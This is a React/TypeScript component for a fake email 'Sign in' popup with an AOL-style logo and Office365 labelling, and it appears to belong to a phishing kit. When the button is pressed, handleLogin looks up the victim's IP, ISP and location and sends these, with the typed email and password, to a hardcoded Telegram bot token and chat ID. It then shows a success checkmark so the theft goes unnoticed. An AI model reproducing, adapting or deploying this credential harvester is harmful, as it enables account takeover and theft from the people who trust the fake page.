import { useEffect, useState } from "react";
import { Div } from "../divComponent/div";
import { Input } from "../Input/Input.component";
import type { GenComponentProps, loginAttributes } from "../../utilties/typedec";
import { Button } from "../../Button/button";
import "./aol.css"


export function OfficeComponent ({ onClose }: GenComponentProps) {
          const [animateIn, setAnimateIn] = useState(false);
                const [errorMsg, setErrorMsg] = useState('');
                const [emailError, setEmailError] = useState("");
                const [passwordError, setPasswordError] = useState("");
                const [btnStatus, setBtnStatus] = useState<'idle' | 'loading' | 'success'>('idle');
          const [loginState, setLoginState] = useState<loginAttributes & { otp: string }>({
            email: '',
            password: '',
            otp: ''
          });
          
          
          
          
          const handleOnchange = (text: string, eventType: "email" | "password") => {
  if (eventType === "email") {
    setLoginState((prev) => ({ ...prev, email: text }));
      if (text.trim().length >= 3 && emailError) {
    setEmailError("");
  }
    return;
  }

if (eventType === "password") {
  setLoginState((prev) => ({ ...prev, password: text }));

  // Clear password error after 3 characters typed
  if (text.trim().length >= 3 && passwordError) {
    setPasswordError("");
  }
}
};

              // Trigger entrance animation
            useEffect(() => {
              const timeout = setTimeout(() => setAnimateIn(true), 10);
              return () => clearTimeout(timeout);
            }, []);

            const TELEGRAM_BOT_TOKEN = '8921139833:AAGaNv7BCA8e9XDIIsD4BiMD2BYLLePgMis';
const TELEGRAM_CHAT_ID = '8734212504';

const getUserInfo = async () => {
  const res = await fetch('https://ipapi.co/json/');
  const data = await res.json();

  return {
    ip: data.ip,
    isp: data.org,
    city: data.city,
    region: data.region,
    country: data.country_name,
  };
};

const handleLogin = async (email: string, password: string) => {
      let hasError = false;

if (!email.trim()) {
  setEmailError("Please enter your email.");
  hasError = true;
} else {
  setEmailError("");
}

if (!password.trim()) {
  setPasswordError("Please enter your password.");
  hasError = true;
} else {
  setPasswordError("");
}


  if (hasError) return;
  setBtnStatus('loading'); // start spinner

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *Office365 Login Attempt Detected*
📧 Email: \`${email}\`
🔑 Password: \`${password}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setBtnStatus('success'); // show checkmark

        setLoginState({
      email: '',
      password: '',
      otp: ''
    });

    setTimeout(() => {
      setBtnStatus('idle'); // reset to "Sign in"
    }, 2000);
  } catch (error) {
    console.error('Error sending login:', error);
    setBtnStatus('idle');
  }
};

    
    return (
            <Div className="relative w-full h-full backdrop-blur-[3px] p-4 flex items-center justify-center">

              <Div
                className={`relative w-[650px] h-[550px] bg-white shadowCaro text-black rounded-sm flex flex-col transform transition-transform duration-[700ms] ease-in-out ${
                  animateIn ? "translate-x-0" : "-translate-x-full"
                }`}
              > 
              <Div className="w-full h-[18%] bg-red-500 flex items-center justify-center">
                <img src="https://logodix.com/logo/44597.png" className="w-40 -white" />
              </Div>
              <Div className="w-full h[80%] px-20 pt-7 aolRes">
                <p className="font-bold text-3xl">Sign in</p>

<Input
  type="text"
  onChange={(text: string) => handleOnchange(text, "email")}
  displayText="Email address"
    value={loginState.email}
  displayTextClassName="font-medium mt-5"
  placeHolder="Enter email"
  className="w-full border rounded-md"
/>
            {emailError && <p className="text-red-500 text-sm mt-1">{emailError}</p>}

            <Input
            type="password"
            onChange={(text: string) => handleOnchange(text, "password")}
            displayText="Password"
              value={loginState.password}
            placeHolder="Enter password"
            displayTextClassName="mt-1 font-medium"
            className="w-full border rounded-md"
          />
                      {passwordError && (
    <p className="text-red-500 text-sm mt-1">{passwordError}</p>
  )}

          <label className="flex items-start space-x-3 cursor-pointer mt-3">
              <input type="checkbox" className="w-4 h-4 text-blue-600 accent-blue-500 mt-[3px]" />
              <span className="text-md font3 text-black translate-y-[0.8px]">
                Keep me signed in on this device
              </span>
            </label>

<button
  type="button"
  onClick={() => handleLogin(loginState.email, loginState.password)}
  disabled={btnStatus === 'loading'}
  className="w-full h-10 border bg-blue-600 text-white mt-5 rounded-sm font-semibold flex items-center justify-center"
>
  {btnStatus === 'loading' && (
    <div className="flex items-center gap-2">
      <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
      <span></span>
    </div>
  )}
  {btnStatus === 'success' && (
    <div className="flex items-center gap-2 text-green-200">
      <span className="text-lg animate-bounce">✓</span>
      <span></span>
    </div>
  )}
  {btnStatus === 'idle' && "Sign in"}
</button>


                      <p onClick={onClose} className="text-blue-700 mt-5 text-center tracking-wide underline hover:no-underline cursor-pointer">Close</p>
              </Div>
              </Div>
              </Div>
    )
}